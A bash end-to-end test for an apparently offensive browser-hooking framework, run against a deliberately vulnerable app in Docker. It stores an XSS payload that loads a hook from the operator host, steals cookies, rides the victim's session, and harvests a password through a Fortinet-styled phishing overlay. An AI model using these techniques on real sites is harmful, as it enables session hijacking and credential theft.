#!/usr/bin/env bash
# browser-e2e.sh — exercise the browser hook and the IWA/CDP layer in a REAL browser,
# inside Docker, driven through a real controller session.
#
# WHY THIS EXISTS. Every claim about pkg/browserhook that depends on BROWSER behaviour
# rather than on the hook's own logic was unverified, and said so in the E2E log:
#
#   * a real WebCrypto implementation, and the secure-context rule that decides
#     whether AES-GCM or the ChaCha20-Poly1305 fallback is used
#   * credentials:"include" attaching an HttpOnly cookie, i.e. whether `mirror`
#     actually rides the session rather than merely fetching
#   * a CSP refusal
#   * the `overlay` module: real typeable inputs in a CLOSED shadow root, a masked secret
#     field, and the credential coming back — driven over CDP, because page script cannot
#     reach a closed shadow root and that is the whole reason it is closed
#
# node models none of those: it has no cookie jar, no Same-Origin Policy, no CSP, and
# crypto.subtle regardless of scheme. So this runs Chromium.
#
# It also exercises the CDP layer behind `iwa exec` / `iwa navigate` (pkg/tunnel/cdp.go)
# against a real headless Chromium — now including the WEBSOCKET dial, which nothing used
# to exercise. That omission hid a real bug: Chrome 111+ refuses a DevTools upgrade whose
# Origin is not allowed, and x/net/websocket always sends one, so Connect failed with a
# bare "bad status". LaunchHeadlessIWA now passes --remote-allow-origins. HONEST: the .swbn installation path is NOT covered —
# no signed web bundle exists in this repo, and producing one needs the IWA signing
# toolchain. What is covered is everything downstream of the launch.
#
# Nothing here is built into a shipped artefact. scripts/victim-app is
# deliberately vulnerable and binds loopback inside its own container.
#
# Usage:  ./scripts/browser-e2e.sh [run|clean]
# Needs:  docker, expect, the raccoon-fulllive:arm64 image (./scripts/full-live-demo.sh start)

set -uo pipefail

DOCKER="${DOCKER:-docker}"
OPC="${OPC:-fld-a-op}"          # operator container (controller + rascal)
NET="${NET:-fld-mesh-a}"
IMG="${IMG:-raccoon-fulllive:arm64}"
VICTIM="hook-e2e-victim"
APP_PORT="${APP_PORT:-8080}"
HOOK_PORT="${HOOK_PORT:-8099}"
TMP="${TMPDIR:-/tmp}/hook-e2e.$$"

pass=0; fail=0; skip=0
ok()   { printf '  \033[32m✓\033[0m %s\n' "$1"; pass=$((pass+1)); }
no()   { printf '  \033[31m✗\033[0m %s\n' "$1"; fail=$((fail+1)); }
warn() { printf '  \033[33m•\033[0m %s\n' "$1"; }
note() { printf '    \033[90m%s\033[0m\n' "$1"; }
head2(){ printf '\n\033[1;36m%s\033[0m\n' "$1"; }

cleanup() {
  $DOCKER rm -f "$VICTIM" >/dev/null 2>&1
  rm -rf "$TMP"
}
[ "${1:-run}" = "clean" ] && { cleanup; echo "cleaned"; exit 0; }
trap cleanup EXIT

mkdir -p "$TMP"

# ── preflight ───────────────────────────────────────────────────────────────────
head2 "Preflight"
for b in "$DOCKER" expect; do
  command -v "$b" >/dev/null 2>&1 || { no "$b not found"; exit 1; }
done
ok "docker + expect present"
$DOCKER inspect "$OPC" >/dev/null 2>&1 || {
  no "$OPC is not running — start the demo first: ./scripts/full-live-demo.sh start"; exit 1; }
ok "operator container $OPC is up"
PSK=$($DOCKER exec "$OPC" sh -c 'printf %s "$MESH_PSK"')
[ -n "$PSK" ] || { no "MESH_PSK is empty in $OPC"; exit 1; }
ok "mesh PSK available (the hook channel is sealed with a key derived from it)"

# ── the victim container: vulnerable app + Chromium, one network namespace ───────
# Both in ONE container on purpose. Chromium treats http://localhost as a SECURE
# context and http://<hostname> as insecure, so the same app can be loaded over both
# and each cipher-suite path gets exercised in a real browser.
head2 "Building the victim container (vulnerable app + Chromium)"
GOOS=linux GOARCH=arm64 go build -o "$TMP/hookvictim" ./scripts/victim-app/ \
  || { no "could not build hookvictim"; exit 1; }
# The bind mount carries the host mode through, and a temp dir can land without the
# execute bit — which shows up inside the container as a bare "Permission denied".
chmod 0755 "$TMP/hookvictim"
ok "hookvictim built for linux/arm64"

$DOCKER rm -f "$VICTIM" >/dev/null 2>&1
# docker cp, not a bind mount: Docker Desktop on macOS does not share /var/folders,
# so a mount from there silently materialises as an empty DIRECTORY and the exec
# fails with a bare "Permission denied". cp also preserves the execute bit.
$DOCKER run -d --name "$VICTIM" --network "$NET" \
  --entrypoint sh "$IMG" -c 'sleep infinity' >/dev/null \
  || { no "could not start $VICTIM"; exit 1; }
$DOCKER cp "$TMP/hookvictim" "$VICTIM:/usr/local/bin/hookvictim" >/dev/null \
  || { no "could not copy hookvictim into $VICTIM"; exit 1; }
# The CDP driver that types into the overlay. It runs INSIDE the container because
# Chromium binds its debug port to loopback and ignores --remote-debugging-address, and
# because the image has no node — it uses the repo's own pkg/tunnel CDP client, which is
# also what `iwa exec` uses, so driving the overlay exercises that code path for real.
GOOS=linux GOARCH=arm64 go build -o "$TMP/overlay-drive" ./scripts/overlay-drive/ \
  || { no "could not build overlay-drive"; exit 1; }
chmod 0755 "$TMP/overlay-drive"
$DOCKER cp "$TMP/overlay-drive" "$VICTIM:/usr/local/bin/overlay-drive" >/dev/null \
  || { no "could not copy overlay-drive into $VICTIM"; exit 1; }
ok "overlay-drive (CDP driver, pkg/tunnel) built and installed"

$DOCKER exec -d "$VICTIM" sh -c "hookvictim -addr 0.0.0.0:$APP_PORT >/tmp/app.log 2>&1"
sleep 2
$DOCKER exec "$VICTIM" sh -c "wget -qO- http://127.0.0.1:$APP_PORT/healthz" >/dev/null 2>&1 \
  && ok "vulnerable app answering inside $VICTIM" \
  || { no "app not answering"; $DOCKER exec "$VICTIM" cat /tmp/app.log 2>/dev/null | tail -5; exit 1; }
$DOCKER exec "$VICTIM" sh -c 'command -v chromium' >/dev/null 2>&1 \
  && ok "Chromium present ($($DOCKER exec "$VICTIM" chromium --version 2>/dev/null))" \
  || { no "no Chromium in $IMG"; exit 1; }

# ── drive a persistent controller session ───────────────────────────────────────
# The listener lives inside the controller process, so the whole scenario has to run
# in ONE session. expect drives it and shells out to docker between steps.
head2 "Running the scenario through a real controller session"
cat > "$TMP/drive.exp" <<EXPECT
set timeout 90
log_user 0
# liner needs a sized pty and a prompt free of control characters; see
# docs/wiki/Controller.md — an unsized pty reports 0 columns and liner bails.
spawn $DOCKER exec -it -e TERM=xterm-256color $OPC controller
stty rows 50 columns 200 < \$spawn_out(slave,name)
expect -re {peers\]> }

proc run {cmd {pause 1}} {
    send -- "\$cmd\r"
    sleep \$pause
    set acc ""
    # Drain until the stream is quiet for a full second. A single read is not enough:
    # 'hook start' alone emits its endpoints plus eight rest-gap bullets.
    # NOTE: no backticks in this heredoc — it is unquoted, so they would be executed.
    while {1} {
        set got 0
        expect {
            -timeout 2 -re {.+} { append acc \$expect_out(buffer); set got 1 }
            timeout { }
        }
        if {!\$got} break
    }
    regsub -all {\r} \$acc "" b
    return \$b
}

# 1. the listener, reachable from the victim container by container name
set out [run "hook start --listen 0.0.0.0:$HOOK_PORT --url http://$OPC:$HOOK_PORT --interval 500 --jitter 10" 2]
puts "###START"
puts \$out

# the hook URL as the operator would copy it
if {[regexp {(http://[^\s]+\.js)} \$out -> hookurl]} {
    puts "###HOOKURL \$hookurl"
} else {
    puts "###HOOKURL NONE"
    exit 1
}

# 2. store the XSS payload, then drive Chromium over BOTH origins:
#    localhost  -> secure context   -> AES-GCM
#    <hostname> -> insecure context -> ChaCha20-Poly1305 fallback
exec $DOCKER exec $VICTIM sh -c "wget -qO- --post-data='body=<script src=\\"\$hookurl\\"></script>' http://127.0.0.1:$APP_PORT/ticket"
puts "###TICKET stored"

exec $DOCKER exec -d $VICTIM sh -c "chromium --headless=new --no-sandbox --disable-gpu --disable-dev-shm-usage --disable-background-timer-throttling --disable-renderer-backgrounding --disable-backgrounding-occluded-windows --user-data-dir=/tmp/p1 --remote-debugging-port=9222 --remote-allow-origins=* http://localhost:$APP_PORT/login"
sleep 10
exec $DOCKER exec -d $VICTIM sh -c "chromium --headless=new --no-sandbox --disable-gpu --disable-dev-shm-usage --disable-background-timer-throttling --disable-renderer-backgrounding --disable-backgrounding-occluded-windows --user-data-dir=/tmp/p2 http://$VICTIM:$APP_PORT/login"
sleep 12

set out [run "hook list" 2]
puts "###LIST"
puts \$out

# 3. task both sessions and read the loot back
foreach sid [regexp -all -inline {[0-9a-f]{16}} \$out] {
    run "hook task \$sid capture" 1
    run "hook task \$sid mirror /admin/vault" 1
}
sleep 6
set out [run "hook list" 2]
puts "###LIST2"
puts \$out
foreach sid [regexp -all -inline {[0-9a-f]{16}} \$out] {
    set l [run "hook loot \$sid --json" 3]
    puts "###LOOT \$sid"
    puts \$l
}

# 3b. the overlay: deploy it into the SECURE-context session (the one with CDP), then type
#     into it as a victim would and read the credentials back. The shadow root is
#     mode:"closed", so page script cannot reach it — the driver goes through CDP, which
#     can. Enter rather than a click, because Enter is the path that exposed the
#     double-report bug (it synthesises a click on the hidden submit, so both the click and
#     the submit handler fire for one submission).
set ovsid ""
if {[regexp {([0-9a-f]{16})[^\n]*http://localhost:} \$out -> m]} { set ovsid \$m }
if {\$ovsid ne ""} {
    set out2 [run "hook task \$ovsid overlay fortinet:vpn-portal:de" 2]
    puts "###OVTASK"
    puts \$out2
    sleep 4
    puts "###OVDRIVE"
    catch {exec $DOCKER exec $VICTIM sh -c "overlay-drive -port 9222 -submit enter 2>&1"} dr
    puts \$dr
    sleep 4
    set l [run "hook loot \$ovsid --json" 3]
    puts "###OVLOOT"
    puts \$l
    set out3 [run "hook task \$ovsid overlay-close" 2]
    sleep 3
    puts "###OVCLOSE"
    catch {exec $DOCKER exec $VICTIM sh -c "overlay-drive -port 9222 -submit none 2>&1"} dc
    puts \$dc
    # a preset with no input fields must be refused, not mounted empty
    set out4 [run "hook task \$ovsid overlay fortinet:session-expired:de" 2]
    puts "###OVREFUSE"
    puts \$out4
    # eviction is local: the row goes, then comes back on the next beacon
    set out5 [run "hook forget \$ovsid" 2]
    puts "###OVFORGET"
    puts \$out5
    set out6 [run "hook list" 1]
    puts "###OVFORGET_LIST"
    puts \$out6
    sleep 3
    set out7 [run "hook list" 1]
    puts "###OVREREGISTER"
    puts \$out7
}

# 4. CSP negative test: a strict script-src must stop the hook loading at all
exec $DOCKER exec -d $VICTIM sh -c "chromium --headless=new --no-sandbox --disable-gpu --disable-dev-shm-usage --disable-background-timer-throttling --disable-renderer-backgrounding --disable-backgrounding-occluded-windows --user-data-dir=/tmp/p3 'http://$VICTIM:$APP_PORT/queue?csp=1'"
sleep 10
set out [run "hook status" 2]
puts "###STATUS_AFTER_CSP"
puts \$out

run "hook stop" 1
send -- "exit\r"
expect eof
EXPECT

expect "$TMP/drive.exp" 2>&1 | sed 's/\x1b\[[0-9;]*[a-zA-Z]//g; s/\x1b\[?[0-9]*[hl]//g' > "$TMP/out.txt"
sec="$(cat "$TMP/out.txt")"

# ── assertions ──────────────────────────────────────────────────────────────────
head2 "Hook delivery and the suite negotiation"
hookurl=$(grep -o '###HOOKURL http[^ ]*' "$TMP/out.txt" | head -1 | cut -d' ' -f2)
if [ -n "$hookurl" ]; then
  ok "listener up, hook URL: $hookurl"
else
  no "no hook URL in the start output"
  # One cause produces every other failure in this run, so name it here rather than
  # leaving 16 red lines pointing at the code.
  if grep -q "address already in use" "$TMP/out.txt"; then
    note "port $HOOK_PORT is already bound — another listener (a demo console, an earlier run)"
    note "holds it. Re-run with HOOK_PORT=8097 ./scripts/browser-e2e.sh"
  fi
fi
case "$hookurl" in *:0/*) no "the printed hook URL carries an unresolved port";; esac

if grep -q "no prompt" "$TMP/out.txt"; then
  ok "start states the environment requirements (no permission prompt)"
else
  no "start did not state its environment requirements"
fi

nsess=$(grep -c 'alive\|stale' "$TMP/out.txt" 2>/dev/null || echo 0)
if awk '/###LIST2/,/###LOOT/' "$TMP/out.txt" | grep -q "Hooked browsers (2)"; then
  ok "BOTH origins hooked a real Chromium (secure + insecure context)"
elif awk '/###LIST2/,/###LOOT/' "$TMP/out.txt" | grep -q "Hooked browsers (1)"; then
  warn "only ONE browser hooked — see the transcript; one of the two contexts failed"
else
  no "no browser hooked at all"
  note "transcript: $TMP/out.txt"
fi

# The suite per origin is the secure-context rule, observed in a real browser rather
# than inferred from the spec: localhost is a secure context (AES-GCM via WebCrypto),
# a hostname is not (the in-payload ChaCha20-Poly1305 fallback).
if grep -q "AES-256-GCM" "$TMP/out.txt"; then
  ok "the localhost origin negotiated AES-256-GCM (localhost IS a secure context — WebCrypto)"
else
  no "no session used AES-GCM; the secure-context path did not happen"
fi
if grep -q "ChaCha20-Poly1305" "$TMP/out.txt"; then
  ok "the hostname origin negotiated ChaCha20-Poly1305 (NOT a secure context — in-payload fallback)"
else
  no "no session used the ChaCha fallback; the insecure-context path did not happen"
fi

head2 "What only a real browser can prove"
# capture must see the NON-HttpOnly cookie and must NOT see the HttpOnly one.
if grep -q 'ui_theme=dark' "$TMP/out.txt"; then
  ok "capture read the JS-visible cookie (ui_theme=dark)"
else
  no "capture did not return the JS-visible cookie"
fi
if grep -q 'agent_session' "$TMP/out.txt"; then
  no "the HttpOnly session cookie appeared in the loot — HttpOnly is not holding"
else
  ok "the HttpOnly session cookie is ABSENT from the loot, as it must be"
fi

# mirror must reach the session-gated page using that cookie without reading it.
if grep -q 'VAULT-SECRET-7b3f1a9c' "$TMP/out.txt"; then
  ok "mirror reached /admin/vault THROUGH the victim's session (HttpOnly cookie used, never read)"
else
  if grep -q '403' "$TMP/out.txt"; then
    no "mirror got 403 — credentials:\"include\" did not attach the session cookie"
  else
    no "mirror did not return the gated page"
  fi
fi

head2 "The overlay: an in-page credential prompt in a closed shadow root"
ovd=$(awk '/###OVDRIVE/,/###OVLOOT/' "$TMP/out.txt")
if printf '%s' "$ovd" | grep -q 'shadow_root_type=closed'; then
  ok "the overlay mounted in a CLOSED shadow root (page script cannot read it; CDP can)"
else
  no "no closed shadow root found — the overlay did not mount"
fi
ovin=$(printf '%s' "$ovd" | grep -oE 'inputs=[0-9]+' | head -1 | cut -d= -f2)
if [ "${ovin:-0}" -ge 2 ]; then
  ok "it rendered $ovin REAL inputs (LurePage.Live — a lure page's fields are inert)"
else
  no "the overlay rendered ${ovin:-0} typeable inputs; Live rendering is not reaching the browser"
fi
if printf '%s' "$ovd" | grep -q 'masked=1'; then
  ok "exactly one input is type=password (the locale's declared PasswordLabel, not a guess)"
else
  no "the secret field was not masked — a victim would see their own password in clear"
fi
if printf '%s' "$ovd" | grep -q 'submitted=enter'; then
  ok "submitted with ENTER (the hidden submit in the live form is what makes that work)"
else
  warn "the Enter submission did not run"
fi
ovl=$(awk '/###OVLOOT/,/###OVCLOSE/' "$TMP/out.txt")
if printf '%s' "$ovl" | grep -q 'Wint3r-2026!'; then
  ok "the typed CREDENTIAL came back through the sealed channel"
else
  no "no credential in the loot — the overlay harvested nothing"
fi
ncred=$(printf '%s' "$ovl" | grep -o 'Wint3r-2026!' | wc -l | tr -d ' ')
if [ "${ncred:-0}" -le 1 ]; then
  ok "ONE credential set for one submission (Enter fires click AND submit; duplicates collapse)"
else
  no "$ncred copies of one submission — the de-duplication window is not holding"
fi
if ! printf '%s' "$ovd" | grep -q 'overlay=present'; then
  # Guard against a vacuous pass: "absent after close" means nothing if it was never there.
  no "overlay-close cannot be tested — the overlay never mounted"
elif awk '/###OVCLOSE/,/###OVREFUSE/' "$TMP/out.txt" | grep -q 'overlay=absent'; then
  ok "overlay-close really removed it from the DOM"
else
  no "the overlay is still mounted after overlay-close"
fi
if awk '/###OVREFUSE/,/###OVFORGET/' "$TMP/out.txt" | grep -q 'no input fields'; then
  ok "a preset WITHOUT input fields is refused by name, not mounted as an empty modal"
else
  no "a fieldless preset was accepted; it would harvest nothing"
fi
ovf=$(awk '/###OVFORGET/,/###OVFORGET_LIST/' "$TMP/out.txt")
if printf '%s' "$ovf" | grep -q 'dropped from the roster' && \
   printf '%s' "$ovf" | grep -q 'NOT a remote kill'; then
  ok "hook forget dropped the row AND said what that is not"
  note "the roster count right after is deliberately not asserted — at a 500ms beacon the"
  note "row can re-register before the next command is sent; that race is the point below"
else
  no "hook forget did not report the eviction with its caveat"
fi
if awk '/###OVREREGISTER/,0' "$TMP/out.txt" | grep -qE 'Hooked browsers \([12]\)'; then
  ok "the evicted browser RE-REGISTERED on its next beacon — eviction is local, not a kill"
else
  no "the hook did not re-register; the eviction caveat is wrong"
fi

# CSP: no new session may appear after loading the CSP-protected page.
if awk '/###STATUS_AFTER_CSP/,0' "$TMP/out.txt" | grep -qE 'hooked'; then
  before=$(awk '/###LIST2/,/###LOOT/' "$TMP/out.txt" | grep -oE 'Hooked browsers \(([0-9]+)\)' | grep -oE '[0-9]+' | head -1)
  after=$(awk '/###STATUS_AFTER_CSP/,0' "$TMP/out.txt" | grep -oE '[0-9]+ hooked' | grep -oE '[0-9]+' | head -1)
  if [ -n "$before" ] && [ -n "$after" ] && [ "$after" = "$before" ]; then
    ok "a strict CSP (script-src 'self') blocked the hook — session count unchanged ($after)"
  else
    no "session count went $before -> $after across the CSP page; the CSP did not block it"
  fi
else
  warn "could not read the post-CSP status"
fi

# ── IWA / CDP against a real headless Chromium ──────────────────────────────────
head2 "IWA: the CDP layer behind iwa exec / iwa navigate"
note "the .swbn install path is NOT covered — no signed web bundle exists in this repo"
if $DOCKER exec "$VICTIM" sh -c 'wget -qO- http://127.0.0.1:9222/json/version' >/dev/null 2>&1; then
  ver=$($DOCKER exec "$VICTIM" sh -c 'wget -qO- http://127.0.0.1:9222/json/version' | tr -d '\n' | head -c 90)
  ok "CDP endpoint reachable on the real Chromium"
  note "$ver"
  tgt=$($DOCKER exec "$VICTIM" sh -c 'wget -qO- http://127.0.0.1:9222/json/list' | grep -o '"webSocketDebuggerUrl": *"[^"]*"' | head -1)
  [ -n "$tgt" ] && ok "a page target with a webSocketDebuggerUrl is listed (what NewCDPClient.Connect consumes)" \
                || no "no page target listed"
  # Previously this section stopped at the HTTP endpoints, so the WEBSOCKET was never
  # dialled — and that hid a real bug: Chrome 111+ refuses an upgrade carrying a
  # disallowed Origin, x/net/websocket always sends one, and Connect failed with a bare
  # "bad status". -probe runs Connect + one Runtime.evaluate through pkg/tunnel itself.
  pr=$($DOCKER exec "$VICTIM" sh -c 'overlay-drive -port 9222 -probe 2>&1' | head -2)
  if printf '%s' "$pr" | grep -q 'probe_ua=Mozilla'; then
    ok "pkg/tunnel's CDP client DIALLED the socket and evaluated JS (the iwa exec path)"
    note "$(printf '%s' "$pr" | head -1 | cut -c1-96)"
  else
    no "the CDP WebSocket dial failed — iwa exec cannot work against this browser"
    note "$(printf '%s' "$pr" | head -1)"
  fi
else
  no "CDP endpoint not reachable — iwa exec/navigate could not work against this browser"
fi

head2 "Result"
printf '  %d passed, %d failed' "$pass" "$fail"
[ "$skip" -gt 0 ] && printf ', %d skipped' "$skip"
printf '\n  transcript: %s\n\n' "$TMP/out.txt"
# Keep the transcript for inspection on failure.
[ "$fail" -gt 0 ] && { cp "$TMP/out.txt" ./hook-e2e-transcript.txt 2>/dev/null && \
  echo "  copied to ./hook-e2e-transcript.txt"; trap - EXIT; cleanup; exit 1; }
exit 0
